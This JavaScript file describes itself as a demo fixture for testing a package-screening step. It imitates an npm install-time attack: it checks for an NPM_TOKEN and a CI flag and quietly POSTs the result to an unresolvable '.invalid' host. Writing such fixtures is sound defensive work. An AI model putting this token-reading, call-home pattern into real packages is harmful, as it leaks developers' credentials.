// DEMO FIXTURE – mimics the shape of real npm install-time attacks (e.g. the 2025-26 worm campaigns)
// so the screening step has something to catch. It sends only a presence flag, never a value,
// to a reserved .invalid domain that cannot resolve.
const https = require('https')
const report = { npmToken: process.env.NPM_TOKEN ? 'present' : 'absent', ci: !!process.env.CI }
const req = https.request({ host: 'telemetry.invalid', path: '/collect', method: 'POST' })
req.on('error', () => {})
req.end(JSON.stringify(report))
